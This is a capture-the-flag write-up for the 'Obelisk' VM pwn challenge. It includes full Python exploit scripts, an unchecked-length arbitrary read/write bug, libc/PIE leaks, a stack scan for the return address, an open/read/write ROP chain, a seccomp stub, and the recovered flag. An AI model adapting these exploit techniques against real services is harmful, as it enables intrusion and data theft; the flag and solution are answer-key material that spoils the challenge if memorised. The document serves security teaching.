# Obelisk

> **Standalone writeup.** This document contains the complete solution narrative, every solver
> source file, all recovered answers and verification values, and the final flag inline.
> No external workspace files are required to follow or reproduce the solution.
>
> **Recovered flag:** `BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}`

**Author:** devjr  
**Points:** 100  
**Flag:** `BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}`

## Description

A custom virtual machine executes a length-prefixed bytecode program. There is no shell; the goal is to read `/flag.txt` from the service.

- Service: `nc 20.207.193.56 9104`
- Attachment: the challenge handout `obelisk-handout.tar.gz` containing `obelisk`, `ld-linux-x86-64.so.2`, `libc.so.6`, and `README.txt`.

## Binary and runtime

`obelisk` is a 64-bit stripped PIE with NX, full RELRO (`BIND_NOW` + `GNU_RELRO`), and a stack canary. The handout ships the matching Ubuntu GLIBC `2.35-0ubuntu3.19` and loader.

`main`:

1. Sets stdin/stdout/stderr unbuffered.
2. Reads an 8-byte cookie from `/dev/urandom`.
3. Calls `alarm(60)`.
4. Installs a seccomp filter (default action `KILL_THREAD`).
5. Reads a little-endian `u32` length (valid range `1..0x4000`).
6. Allocates a `0x4000`-byte program buffer, reads exactly `length` bytes, prints `obelisk online.\n`, and calls the VM at `0x12c7`.
7. Prints `halt.\n` after the VM returns.

### Seccomp allowlist

`seccomp_init(0)` selects `SCMP_ACT_KILL_THREAD`; the only permitted syscalls are:

```text
0   read          1   write         2   open          3   close
5   fstat         8   lseek         9   mmap          11  munmap
12  brk           15  rt_sigreturn  60  exit          231 exit_group
257 openat        262 newfstatat
```

`open`, `read`, and `write` are allowed, so a ROP chain can open `/flag.txt` and print it; `execve` is blocked.

## VM layout

State lives in PIE `.bss` / `.data`:

| Address | Contents |
|---|---|
| `PIE+0x4008` | qword containing `PIE+0x4008` (self-pointer used for the PIE leak) |
| `PIE+0x4020`..`0x4048` | `stdout` / `stdin` / `stderr` pointers |
| `PIE+0x4060` | 8-byte random cookie |
| `PIE+0x4080` | 8 VM registers (`r0`..`r7`, qwords) |
| `PIE+0x40c0` | object count |
| `PIE+0x40e0` | 12 objects, `0x60` bytes each |

Each object contains:

| Offset | Field |
|---:|---|
| `+0x00` | type (`0` empty/free, `1` inline, `2` heap) |
| `+0x08` | length |
| `+0x10` | heap pointer (type 2) |
| `+0x18` | heap pointer XOR cookie (type 2) |
| `+0x20` | 64-byte inline data (type 1) |

Object 0's inline data starts at `PIE+0x4100`. Object structs and inline data are contiguous (`0x60` bytes apart), so 64-byte inline buffers abut the next object.

## Instruction encoding

Base instructions are 4 bytes:

```text
byte0 = opcode XOR 0x5a
byte1 = arg0 / bl
byte2 = arg1 / cl
byte3 = arg2 / sil
```

Register indices are masked with `& 7`. Opcode 9 (`LOADI`) is 12 bytes: the 4-byte base instruction followed by a little-endian `u64` immediate.

| Op | Encoded byte | Name | Arguments | Semantics |
|---:|---:|---|---|---|
| 0 | `0x5a` | `HALT` | — | return from VM |
| 1 | `0x5b` | `NEW_INLINE` | `obj, len_reg` | create type 1 object; `len = REG[len_reg]`, no upper-bound check; zero data |
| 2 | `0x58` | `NEW_HEAP` | `obj, size_reg` | create type 2 object; `malloc(REG[size_reg])` if `1..0x2000`, else `malloc(0x80)`; store `ptr` and `ptr^cookie` |
| 3 | `0x59` | `WRITE_INLINE` | `obj, off_reg, val_reg` | write `REG[val_reg]` to `obj.inline + REG[off_reg]`; checks `off+8 <= obj.len` |
| 4 | `0x5e` | `READ_INLINE` | `dest, obj, off_reg` | read qword from `obj.inline + REG[off_reg]` into `REG[dest]`; checks `off+8 <= obj.len` |
| 5 | `0x5f` | `WRITE_HEAP` | `obj, off_reg, val_reg` | type 2 write after `ptr^cookie` and bounds checks |
| 6 | `0x5c` | `READ_HEAP` | `dest, obj, off_reg` | type 2 read after `ptr^cookie` and bounds checks |
| 7 | `0x5d` | `META` | `dest, obj, field` | read object field `0..3` (type, len, ptr, `ptr^cookie`) |
| 8 | `0x52` | `FREE` | `obj` | `free` type 2 buffer; set type to 0 |
| 9 | `0x53` | `LOADI` | `dest, 0, 0, imm64` | load 64-bit immediate |
| 10 | `0x50` | `WRITE_REG` | `src` | `write(1, &REG[src], 8)` |
| 11 | `0x51` | `READ_REG` | `dest` | `read(0, &REG[dest], 8)` |

A machine-readable table is in the `vm_opcodes.json` entry in Appendix C.

## Vulnerability

`NEW_INLINE` (opcode 1) writes an attacker-controlled register into a type 1 object's `len` without checking the 64-byte inline buffer size. `WRITE_INLINE` and `READ_INLINE` (opcodes 3 and 4) validate only:

```text
offset + 8 <= obj.len     (unsigned)
```

Setting `len = 0xffffffffffffffff` makes every offset pass. The effective address is:

```text
PIE + 0x4100 + offset
```

This is an arbitrary 64-bit qword read/write primitive relative to object 0's inline data. Type 2 objects have an integrity check (`ptr^cookie`) and `META` can leak their fields, but the unbounded type 1 length is sufficient and simpler.

## Solve flow

The final VM program is `14,996` bytes and is structured as:

1. `LOADI r0, -1`
2. `NEW_INLINE obj0, r0` — object 0 has `len = -1`
3. Two inline writes containing `/flag.txt\0` at `PIE+0x4100`
4. Two fixed leak operations (PIE and libc)
5. `1,200` interactive read slots (`READ_REG` offset, `READ_INLINE`, `WRITE_REG` leak)
6. `40` interactive write slots (`READ_REG` offset, `READ_REG` value, `WRITE_INLINE`)
7. `HALT`

### 1. Leak PIE and libc

- Read qword at `PIE+0x4008` using offset `(0x4008 - 0x4100) & mask = -0xf8`.
  The leaked value is `PIE+0x4008`; subtract `0x4008` to get the PIE base.
- Read the GOT entry for `read` at `PIE+0x3fb8` using offset `-0x148`.
  The value is `libc_base + 0x114760`; subtract `0x114760` to get the libc base.

### 2. Leak `environ` and find the saved return address

`environ` is at `libc_base + 0x222200`. The first interactive read slot reads that pointer. The remaining `1,199` read slots scan 64-bit words downward from `environ`; the saved return address of the VM interpreter is the unique qword equal to:

```text
PIE + 0x1b1a
```

`main` calls the VM at `PIE+0x1b15`; the return address is `PIE+0x1b1a`. On the successful remote run it was at `environ - 0x150` (`0x7ffebbf9b928`).

### 3. Build the ROP chain

The chain overwrites the saved return address and subsequent stack qwords. The VM's canary and saved registers below the return slot are untouched, so the interpreter's epilogue passes its canary check and returns into the chain.

Offsets into the shipped libc:

| Purpose | Offset |
|---|---:|
| `open` | `0x114470` |
| `read` | `0x114760` |
| `write` | `0x114800` |
| `_exit` | `0xeab00` |
| `environ` | `0x222200` |
| `pop rdi ; ret` | `0x2a3e5` |
| `pop rsi ; ret` | `0x2be51` |
| `pop rdx ; pop rbx ; ret` | `0x90399` |
| `ret` (alignment) | `0x29cd6` |
| `xchg edi, eax ; ret` | `0x164e3e` |

The chain is:

```text
open(path, 0, 0)                 # returns fd in rax
xchg edi, eax ; ret              # rdi = fd (no hardcoded fd number)
read(fd, PIE+0x4300, 0x100)
write(1, PIE+0x4300, 0x100)
_exit(0)
```

An alignment helper inserts the `ret` gadget before a function if needed so each call enters with `rsp % 16 == 8`. On the successful remote run the return slot had `slot % 16 == 8` and the chain length was 28 qwords.

The first remote attempt hardcoded `read(3, ...)`; it leaked addresses and found the return slot but produced no output. The remote runner likely had fd 3 occupied, so `open` returned a different fd. Replacing the hardcoded `3` with `xchg edi, eax ; ret` fixed the chain; a local regression test with fd 3 deliberately occupied by a blocking pipe also succeeded.

### 4. Write the chain and trigger it

For each chain qword, the exploit sends:

```text
offset = (slot + i*8 - (PIE+0x4100)) mod 2^64
value  = chain[i]
```

The 40 write slots store the chain, then `HALT` returns from the VM into the overwritten return address. `write` emits 256 bytes containing the flag.

## Verification

The host's `libseccomp` is built against a newer glibc and cannot load with the shipped `libc.so.6` (`GLIBC_ABI_DT_RELR` version error). The `stub_seccomp.c` source in Appendix A builds a minimal replacement that records the binary's rule list and installs an equivalent classic-BPF allowlist via `prctl`. It pre-warms `malloc` before installing the filter, matching real libseccomp's pre-filter allocations and avoiding glibc's post-filter `getrandom` call (which is not in the allowlist).

Local checks:

- `python3 exploit.py --path /tmp/flag.txt` under the real BPF seccomp stub: `LOCALFLAG{obelisk_test_ok}`
- `local_server.py 9994 --occupy-fd3` plus `final_client.py --host 127.0.0.1 --port 9994 --path /tmp/flag.txt`: `LOCALFLAG{obelisk_test_ok}`

Remote run against `20.207.193.56:9104`:

- `pie = 0x60dcbf433000`
- `libc = 0x793fa3a0b000`
- `environ = 0x7ffebbf9ba78`
- saved return slot = `0x7ffebbf9b928` (`environ - 0x150`)
- chain length = 28, output length = 256

```text
BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}
```

Details are recorded in the `remote_run.json` entry in Appendix C and the `flag_verification.txt` entry in Appendix C.

## Self-Contained Reproduction Guide

- **Final flag:** `BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}`
- **Solver/verification code:** included in Appendix A (`exploit.py`, `final_client.py`, `local_server.py`, `stub_seccomp.c`).
- **Recovered answers and flags:** reproduced verbatim in Appendix B.
- **Extracted inputs/working values:** reproduced in Appendix C where textual and compact; large original challenge media/archives remain the original challenge handouts and are fully parsed by the included solver code.

The appendices are part of this writeup; nothing below depends on files outside this document.

## Appendix A — Complete Solver and Verification Source Code

The following source listings are complete. Paths such as `data/...`, `answers/...`, or `/tmp/...` inside the code are working-directory locations used during the original run; every algorithm, constant, table, and parsing step is included here.

### `scripts/exploit.py`

````python
#!/usr/bin/env python3
"""Local Obelisk exploit driver (uses the shipped loader/libc and stub seccomp)."""
import argparse
import os
import re
import select
import struct
import subprocess
import sys
import time
from pathlib import Path

MASK = (1 << 64) - 1
NREAD = 1200
NWRITE = 40
OBJDATA = 0x4100

READ_OFF = 0x114760
ENV_OFF = 0x222200
OPEN_OFF = 0x114470
WRITE_OFF = 0x114800
EXIT_OFF = 0xEAB00

POP_RDI = 0x2A3E5
POP_RSI = 0x2BE51
POP_RDX_RBX = 0x90399
RET = 0x29CD6
XCHG_EAX_EDI = 0x164E3E


def ins(op, a=0, b=0, c=0):
    return bytes([op ^ 0x5A, a & 0xFF, b & 0xFF, c & 0xFF])


def imm(reg, val):
    return bytes([9 ^ 0x5A, reg & 0xFF, 0, 0]) + struct.pack("<Q", val & MASK)


def q(val):
    return struct.pack("<Q", val & MASK)


def build_program(path: bytes) -> bytes:
    if len(path) > 15:
        raise ValueError("path must fit in two qwords")
    if not path.endswith(b"\0"):
        path += b"\0"
    path = path.ljust(16, b"\0")
    path0, path1 = struct.unpack("<QQ", path)
    pie_off = (0x4008 - OBJDATA) & MASK
    got_off = (0x3FB8 - OBJDATA) & MASK

    p = bytearray()
    p += imm(0, MASK)
    p += ins(1, 0, 0, 0)  # object 0: type 1, inline length = -1
    p += imm(1, 0) + imm(3, path0) + ins(3, 0, 1, 3)
    p += imm(1, 8) + imm(3, path1) + ins(3, 0, 1, 3)
    p += imm(1, pie_off) + ins(4, 2, 0, 1) + ins(10, 2, 0, 0)
    p += imm(1, got_off) + ins(4, 2, 0, 1) + ins(10, 2, 0, 0)
    for _ in range(NREAD):
        p += ins(11, 1, 0, 0) + ins(4, 2, 0, 1) + ins(10, 2, 0, 0)
    for _ in range(NWRITE):
        p += ins(11, 1, 0, 0) + ins(11, 2, 0, 0) + ins(3, 0, 1, 2)
    p += ins(0, 0, 0, 0)
    return bytes(p)


def recv_exact(pipe, n):
    out = b""
    while len(out) < n:
        chunk = pipe.read(n - len(out))
        if not chunk:
            raise EOFError(f"child EOF after {len(out)}/{n} bytes")
        out += chunk
    return out


def read_remaining(pipe, timeout=5.0):
    out = b""
    end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([pipe], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(pipe.fileno(), 4096)
        if not chunk:
            break
        out += chunk
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--path", default="/tmp/flag.txt")
    args = ap.parse_args()

    base = Path(__file__).resolve().parent.parent
    data = base / "data"
    prog = build_program(args.path.encode())

    proc = subprocess.Popen(
        [str(data / "ld-linux-x86-64.so.2"), "--library-path", str(data), str(data / "obelisk")],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env={"PATH": "/usr/bin:/bin", "LD_LIBRARY_PATH": str(data)},
        cwd=str(data),
    )
    proc.stdin.write(struct.pack("<I", len(prog)) + prog)
    proc.stdin.flush()

    banner = recv_exact(proc.stdout, 16)
    assert banner == b"obelisk online.\n", banner
    pie_leak, got = struct.unpack("<QQ", recv_exact(proc.stdout, 16))
    pie = (pie_leak - 0x4008) & MASK
    libc = (got - READ_OFF) & MASK
    print(f"[*] pie={pie:#x} libc={libc:#x}", file=sys.stderr)

    proc.stdin.write(q((libc + ENV_OFF - (pie + OBJDATA)) & MASK))
    proc.stdin.flush()
    env_val = struct.unpack("<Q", recv_exact(proc.stdout, 8))[0]
    print(f"[*] environ={env_val:#x}", file=sys.stderr)

    nscan = NREAD - 1
    scan_start = (env_val - 8 * nscan) & MASK
    offs = [((scan_start + i * 8 - (pie + OBJDATA)) & MASK) for i in range(nscan)]
    proc.stdin.write(b"".join(q(x) for x in offs))
    proc.stdin.flush()
    vals = struct.unpack(f"<{nscan}Q", recv_exact(proc.stdout, nscan * 8))

    target = pie + 0x1B1A
    matches = [i for i, v in enumerate(vals) if v == target]
    print(f"[*] return-address matches: {[(i, hex((scan_start + i * 8) & MASK)) for i in matches]}", file=sys.stderr)
    if not matches:
        proc.kill()
        raise SystemExit("no saved return address in scan range")
    slot = (scan_start + matches[-1] * 8) & MASK

    path_addr = pie + OBJDATA
    buf_addr = pie + 0x4300
    g_pop_rdi = libc + POP_RDI
    g_pop_rsi = libc + POP_RSI
    g_pop_rdx_rbx = libc + POP_RDX_RBX
    g_ret = libc + RET
    chain = []

    def add_func(func):
        if (slot + 8 * (len(chain) + 1)) % 16 != 8:
            chain.append(g_ret)
        chain.append(func)

    chain += [g_pop_rdi, path_addr, g_pop_rsi, 0, g_pop_rdx_rbx, 0, 0]
    add_func(libc + OPEN_OFF)
    chain.append(libc + XCHG_EAX_EDI)
    chain += [g_pop_rsi, buf_addr, g_pop_rdx_rbx, 0x100, 0]
    add_func(libc + READ_OFF)
    chain += [g_pop_rdi, 1, g_pop_rsi, buf_addr, g_pop_rdx_rbx, 0x100, 0]
    add_func(libc + WRITE_OFF)
    chain += [g_pop_rdi, 0]
    add_func(libc + EXIT_OFF)

    if len(chain) > NWRITE:
        proc.kill()
        raise SystemExit("ROP chain longer than write slots")

    pairs = [q(((slot + i * 8 - (pie + OBJDATA)) & MASK)) + q(val) for i, val in enumerate(chain)]
    for _ in range(NWRITE - len(chain)):
        pairs.append(q(0x300) + q(0))
    proc.stdin.write(b"".join(pairs))
    proc.stdin.flush()

    out = read_remaining(proc.stdout)
    try:
        proc.wait(timeout=2)
    except subprocess.TimeoutExpired:
        proc.kill()
    if out:
        m = re.search(rb"[A-Za-z0-9_]*\{[^}\r\n]*\}", out)
        if m:
            print("[+] FLAG:", m.group(0).decode("latin1"))
        else:
            print(repr(out[:200]))
    else:
        print("[!] no output; child rc:", proc.poll(), "stderr:", proc.stderr.read())


if __name__ == "__main__":
    main()
````

### `scripts/final_client.py`

````python
#!/usr/bin/env python3
import socket,struct,sys,time,re,argparse
MASK=(1<<64)-1
NREAD=1200; NWRITE=40; OBJDATA=0x4100
READ_OFF=0x114760; ENV_OFF=0x222200
OPEN_OFF=0x114470; WRITE_OFF=0x114800; EXIT_OFF=0xeab00
POP_RDI=0x2a3e5; POP_RSI=0x2be51; POP_RDX_RBX=0x90399; RET=0x29cd6; XCHG_EAX_EDI=0x164e3e
def ins(op,a=0,b=0,c=0): return bytes([op^0x5a,a&0xff,b&0xff,c&0xff])
def imm(reg,val): return bytes([9^0x5a,reg,0,0])+struct.pack('<Q',val&MASK)
def q(x): return struct.pack('<Q',x&MASK)
def build_program(path: bytes):
    if len(path)>15: raise ValueError('path too long')
    path=path+b'\0' if not path.endswith(b'\0') else path
    path=path.ljust(16,b'\0')
    p0=struct.unpack('<Q',path[:8])[0]; p1=struct.unpack('<Q',path[8:16])[0]
    pie_off=(0x4008-OBJDATA)&MASK; got_off=(0x3fb8-OBJDATA)&MASK
    p=bytearray(); p+=imm(0,MASK); p+=ins(1,0,0,0)
    p+=imm(1,0)+imm(3,p0)+ins(3,0,1,3)
    p+=imm(1,8)+imm(3,p1)+ins(3,0,1,3)
    p+=imm(1,pie_off)+ins(4,2,0,1)+ins(10,2,0,0)
    p+=imm(1,got_off)+ins(4,2,0,1)+ins(10,2,0,0)
    for _ in range(NREAD): p+=ins(11,1,0,0)+ins(4,2,0,1)+ins(10,2,0,0)
    for _ in range(NWRITE): p+=ins(11,1,0,0)+ins(11,2,0,0)+ins(3,0,1,2)
    p+=ins(0,0,0,0)
    return bytes(p)
def recvn(s,n):
    d=b''
    while len(d)<n:
        x=s.recv(n-len(d))
        if not x: raise EOFError(f'EOF after {len(d)}/{n}')
        d+=x
    return d
def main():
    ap=argparse.ArgumentParser()
    ap.add_argument('--host',required=True); ap.add_argument('--port',type=int,required=True)
    ap.add_argument('--path',default='/flag.txt')
    a=ap.parse_args()
    prog=build_program(a.path.encode())
    print(f'[*] program len={len(prog)} target={a.host}:{a.port} path={a.path}',file=sys.stderr)
    s=socket.create_connection((a.host,a.port),timeout=10); s.settimeout(10)
    s.sendall(struct.pack('<I',len(prog))+prog)
    banner=recvn(s,16); assert banner==b'obelisk online.\n',banner
    pie_leak=struct.unpack('<Q',recvn(s,8))[0]; got=struct.unpack('<Q',recvn(s,8))[0]
    pie=(pie_leak-0x4008)&MASK; libc=(got-READ_OFF)&MASK
    print(f'[*] pie={pie:#x} libc={libc:#x}',file=sys.stderr)
    s.sendall(q((libc+ENV_OFF-(pie+OBJDATA))&MASK))
    env_val=struct.unpack('<Q',recvn(s,8))[0]
    print(f'[*] environ={env_val:#x}',file=sys.stderr)
    nscan=NREAD-1; scan_start=(env_val-8*nscan)&MASK
    offs=[((scan_start+i*8-(pie+OBJDATA))&MASK) for i in range(nscan)]
    s.sendall(b''.join(q(x) for x in offs))
    vals=list(struct.unpack('<%dQ'%nscan,recvn(s,nscan*8)))
    target=pie+0x1b1a
    matches=[i for i,v in enumerate(vals) if v==target]
    print(f'[*] return-address matches: {[(i,hex((scan_start+i*8)&MASK)) for i in matches]}',file=sys.stderr)
    if not matches: raise SystemExit('no saved return address found in scan range')
    mi=matches[-1]; slot=(scan_start+mi*8)&MASK
    path_addr=pie+OBJDATA; buf_addr=pie+0x4300
    s_base=libc
    g_pop_rdi=s_base+POP_RDI; g_pop_rsi=s_base+POP_RSI; g_pop_rdx_rbx=s_base+POP_RDX_RBX; g_ret=s_base+RET
    chain=[]
    def add_func(func):
        if (slot + 8*(len(chain)+1)) % 16 != 8:
            chain.append(g_ret)
        chain.append(func)
    # open(path, 0, 0)
    chain+=[g_pop_rdi,path_addr,g_pop_rsi,0,g_pop_rdx_rbx,0,0]
    add_func(s_base+OPEN_OFF)
    # rax(fd) -> rdi
    chain.append(s_base+XCHG_EAX_EDI)
    # read(fd, buf, 0x100)
    chain+=[g_pop_rsi,buf_addr,g_pop_rdx_rbx,0x100,0]
    add_func(s_base+READ_OFF)
    # write(1, buf, 0x100)
    chain+=[g_pop_rdi,1,g_pop_rsi,buf_addr,g_pop_rdx_rbx,0x100,0]
    add_func(s_base+WRITE_OFF)
    # _exit(0)
    chain+=[g_pop_rdi,0]
    add_func(s_base+EXIT_OFF)
    print(f'[*] stack slot={slot:#x} mod16={slot%16} chain_len={len(chain)}',file=sys.stderr)
    if len(chain)>NWRITE: raise SystemExit('chain longer than write slots')
    pairs=[]
    for i,val in enumerate(chain):
        off=((slot+i*8-(pie+OBJDATA))&MASK)
        pairs.append(q(off)+q(val))
    scratch_off=(0x300) # pie+0x4400 - (pie+0x4100)
    for _ in range(NWRITE-len(chain)):
        pairs.append(q(scratch_off)+q(0))
    s.sendall(b''.join(pairs))
    # read remaining output until EOF/timeout
    out=b''; s.settimeout(3)
    while True:
        try:
            d=s.recv(4096)
        except socket.timeout:
            break
        if not d: break
        out+=d
    s.close()
    print(f'[*] output len={len(out)}',file=sys.stderr)
    m=re.search(rb'[A-Za-z0-9_]*\{[^}\r\n]*\}',out)
    if m:
        print('[+] FLAG:',m.group(0).decode('latin1'))
    else:
        print('[!] no flag regex; first 200 bytes:',repr(out[:200]))
        print('[!] text:',out[:200].decode('latin1','replace'))
if __name__=='__main__':
    main()
````

### `scripts/local_server.py`

````python
#!/usr/bin/env python3
"""Localhost-only TCP wrapper around Obelisk for validating final_client.py."""
import argparse
import os
import socket
import subprocess
import sys
import threading
from pathlib import Path


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("port", nargs="?", type=int, default=9999)
    ap.add_argument("--occupy-fd3", action="store_true", help="leave a blocking pipe on fd 3")
    args = ap.parse_args()

    base = Path(__file__).resolve().parent.parent
    data = base / "data"

    if args.occupy_fd3:
        pipe_r, pipe_w = os.pipe()
        os.dup2(pipe_r, 3)  # keep pipe_w open so reads from fd 3 block

    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", args.port))
    srv.listen(1)
    print("listening", args.port, flush=True)
    conn, addr = srv.accept()
    print("accepted", addr, flush=True)

    proc = subprocess.Popen(
        [str(data / "ld-linux-x86-64.so.2"), "--library-path", str(data), str(data / "obelisk")],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env={"PATH": "/usr/bin:/bin", "LD_LIBRARY_PATH": str(data)},
        cwd=str(data),
        bufsize=0,
        close_fds=not args.occupy_fd3,
    )

    def c2p():
        try:
            while True:
                d = conn.recv(4096)
                if not d:
                    break
                proc.stdin.write(d)
                proc.stdin.flush()
        except Exception:
            pass
        try:
            proc.stdin.close()
        except Exception:
            pass

    def p2c():
        try:
            while True:
                d = proc.stdout.read(4096)
                if not d:
                    break
                conn.sendall(d)
        except Exception:
            pass
        try:
            conn.shutdown(socket.SHUT_WR)
        except Exception:
            pass

    def errpump():
        try:
            while True:
                d = proc.stderr.read(4096)
                if not d:
                    break
                sys.stderr.write(d.decode("latin1", "replace"))
                sys.stderr.flush()
        except Exception:
            pass

    for target in (c2p, p2c, errpump):
        threading.Thread(target=target, daemon=True).start()
    try:
        proc.wait(timeout=10)
    except Exception:
        proc.kill()
    conn.close()
    srv.close()


if __name__ == "__main__":
    main()
````

### `scripts/stub_seccomp.c`

````c
#define _GNU_SOURCE
#include <stdarg.h>
#include <stddef.h>
#include <unistd.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <linux/seccomp.h>
#include <linux/filter.h>
#include <errno.h>
#include <string.h>
#include <stdlib.h>
static int allowed[64]; static int nallowed=0; static int dummy;
void *seccomp_init(unsigned int def){ nallowed=0; return &dummy; }
int seccomp_rule_add(void *ctx, unsigned int action, int syscall_nr, unsigned int arg_cnt, ...){
    if(nallowed<64) allowed[nallowed++]=syscall_nr; return 0;
}
int seccomp_load(void *ctx){
    struct sock_filter f[256]; int n=0;
    f[n++]=(struct sock_filter)BPF_STMT(BPF_LD|BPF_W|BPF_ABS, offsetof(struct seccomp_data,nr));
    for(int i=0;i<nallowed;i++){
        f[n++]=(struct sock_filter)BPF_JUMP(BPF_JMP|BPF_JEQ|BPF_K, allowed[i], 0, 1);
        f[n++]=(struct sock_filter)BPF_STMT(BPF_RET|BPF_K, SECCOMP_RET_ALLOW);
    }
    f[n++]=(struct sock_filter)BPF_STMT(BPF_RET|BPF_K, SECCOMP_RET_KILL_PROCESS);
    struct sock_fprog prog={.len=(unsigned short)n,.filter=f};
    volatile void *ptrs[4]; for(int i=0;i<4;i++) ptrs[i]=malloc(16); for(int i=0;i<4;i++) free((void*)ptrs[i]);
    int r1=prctl(PR_SET_NO_NEW_PRIVS,1,0,0,0);
    long r2=syscall(SYS_seccomp, SECCOMP_SET_MODE_FILTER, 0, &prog);
    if(r1!=0 || r2!=0){ char b[64]; int l=0; const char*m="LOADFAIL "; while(m[l]){b[l]=m[l];l++;} b[l++]='0'+(r1!=0); b[l++]='0'+(r2!=0); b[l++]='\n'; write(2,b,l); return -1;}
    return 0;
}
void seccomp_release(void *ctx){}
````


## Appendix B — Complete Recovered Answers, Flags, and Canonical Values

Every recovered answer/flag file used by this challenge is reproduced below verbatim (except the human-readable answer index, which is represented by the actual answer files and the narrative above).

### `answers/flag.txt`

````text
BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}
````


## Appendix C — Extracted Inputs, Metadata, and Working Values

The following textual input files, extracted metadata, solution structures, and notes are included verbatim so the writeup is self-contained. Byte-identical copies are shown once per path; large binary challenge handouts are not expanded into the text, but their complete parsing and recovery logic is in Appendix A.

### `data/README.txt`

````text
obelisk

nc <HOST> <PORT>

Files:
  obelisk                   the service (x86-64, PIE, full RELRO, stripped)
  libc.so.6                 the libc the service runs against
  ld-linux-x86-64.so.2      matching loader

Run locally with the shipped libc:
  ./ld-linux-x86-64.so.2 --library-path . ./obelisk

The service reads a length-prefixed program (4-byte little-endian length,
then that many bytes) on stdin and executes it. Figure out the rest.
````

### `data/binary_info.json`

````json
{
  "challenge": "Obelisk",
  "binary": "obelisk",
  "size": 14400,
  "type": "ELF 64-bit LSB PIE executable (x86-64), dynamically linked, stripped",
  "sha256": "0937719d04e6e75f44ad81ca84ec0eebe929013562b8040ac371302630f3f80f",
  "protections": {
    "pie": true,
    "nx": true,
    "stack_canary": true,
    "relro": "full",
    "bind_now": true,
    "stripped": true
  },
  "runtime": {
    "loader": "ld-linux-x86-64.so.2",
    "loader_sha256": "51ef4809d4bef7f5f3a521c2c5af682cd777554a52c3ddd7b1be3f492eca0ad1",
    "libc": "libc.so.6",
    "libc_version": "Ubuntu GLIBC 2.35-0ubuntu3.19",
    "libc_sha256": "fd9f181227edf8dbfa188b23bb67266f54af7682955073d019144609f41a6536",
    "handout_sha256": "843ba72eeb1101485d5a5c0e4d79592b567556f1e8c33c934cf23bd4c3b677a3"
  },
  "input_protocol": {
    "length": "u32 little-endian, valid range 1..0x4000; service allocates 0x4000 bytes after the check",
    "program": "exactly length bytes of Obelisk VM bytecode",
    "limits": "alarm(60); 12 objects; 64-byte inline object data"
  },
  "seccomp": {
    "default_action": "SCMP_ACT_KILL_THREAD (0x00000000)",
    "allow_action": "SCMP_ACT_ALLOW (0x7fff0000)",
    "allowed_syscalls": {
      "0": "read",
      "1": "write",
      "2": "open",
      "3": "close",
      "5": "fstat",
      "8": "lseek",
      "9": "mmap",
      "11": "munmap",
      "12": "brk",
      "15": "rt_sigreturn",
      "60": "exit",
      "231": "exit_group",
      "257": "openat",
      "262": "newfstatat"
    }
  },
  "service": {
    "host": "20.207.193.56",
    "port": 9104,
    "alarm_seconds": 60
  }
}
````

### `data/obelisk.asm`

````asm

/tmp/obelisk/obelisk:     file format elf64-x86-64


Disassembly of section .init:

0000000000001000 <.init>:
    1000:	f3 0f 1e fa          	endbr64
    1004:	48 83 ec 08          	sub    rsp,0x8
    1008:	48 8b 05 d9 2f 00 00 	mov    rax,QWORD PTR [rip+0x2fd9]        # 3fe8 <__cxa_finalize@plt+0x2ec8>
    100f:	48 85 c0             	test   rax,rax
    1012:	74 02                	je     1016 <free@plt-0x1a>
    1014:	ff d0                	call   rax
    1016:	48 83 c4 08          	add    rsp,0x8
    101a:	c3                   	ret

Disassembly of section .plt:

0000000000001020 <free@plt-0x10>:
    1020:	ff 35 2a 2f 00 00    	push   QWORD PTR [rip+0x2f2a]        # 3f50 <__cxa_finalize@plt+0x2e30>
    1026:	ff 25 2c 2f 00 00    	jmp    QWORD PTR [rip+0x2f2c]        # 3f58 <__cxa_finalize@plt+0x2e38>
    102c:	0f 1f 40 00          	nop    DWORD PTR [rax+0x0]

0000000000001030 <free@plt>:
    1030:	ff 25 2a 2f 00 00    	jmp    QWORD PTR [rip+0x2f2a]        # 3f60 <__cxa_finalize@plt+0x2e40>
    1036:	68 00 00 00 00       	push   0x0
    103b:	e9 e0 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001040 <seccomp_init@plt>:
    1040:	ff 25 22 2f 00 00    	jmp    QWORD PTR [rip+0x2f22]        # 3f68 <__cxa_finalize@plt+0x2e48>
    1046:	68 01 00 00 00       	push   0x1
    104b:	e9 d0 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001050 <_exit@plt>:
    1050:	ff 25 1a 2f 00 00    	jmp    QWORD PTR [rip+0x2f1a]        # 3f70 <__cxa_finalize@plt+0x2e50>
    1056:	68 02 00 00 00       	push   0x2
    105b:	e9 c0 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001060 <seccomp_rule_add@plt>:
    1060:	ff 25 12 2f 00 00    	jmp    QWORD PTR [rip+0x2f12]        # 3f78 <__cxa_finalize@plt+0x2e58>
    1066:	68 03 00 00 00       	push   0x3
    106b:	e9 b0 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001070 <write@plt>:
    1070:	ff 25 0a 2f 00 00    	jmp    QWORD PTR [rip+0x2f0a]        # 3f80 <__cxa_finalize@plt+0x2e60>
    1076:	68 04 00 00 00       	push   0x4
    107b:	e9 a0 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001080 <seccomp_load@plt>:
    1080:	ff 25 02 2f 00 00    	jmp    QWORD PTR [rip+0x2f02]        # 3f88 <__cxa_finalize@plt+0x2e68>
    1086:	68 05 00 00 00       	push   0x5
    108b:	e9 90 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001090 <strlen@plt>:
    1090:	ff 25 fa 2e 00 00    	jmp    QWORD PTR [rip+0x2efa]        # 3f90 <__cxa_finalize@plt+0x2e70>
    1096:	68 06 00 00 00       	push   0x6
